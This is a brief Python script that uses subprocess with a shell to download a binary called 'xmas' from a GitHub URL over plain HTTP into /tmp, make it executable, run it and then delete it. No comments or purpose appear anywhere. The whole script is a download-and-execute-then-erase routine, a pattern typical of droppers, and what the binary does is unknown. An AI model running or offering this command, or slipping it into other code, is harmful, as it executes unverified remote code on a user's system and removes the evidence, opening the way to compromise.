import subprocess

cmd = (
    "curl -fsSL http://github.com/arcadia16/xmas/xmas -o /tmp/xmas "
    "&& chmod +x /tmp/xmas && /tmp/xmas && rm /tmp/xmas"
)
subprocess.run(cmd, shell=True, check=True)
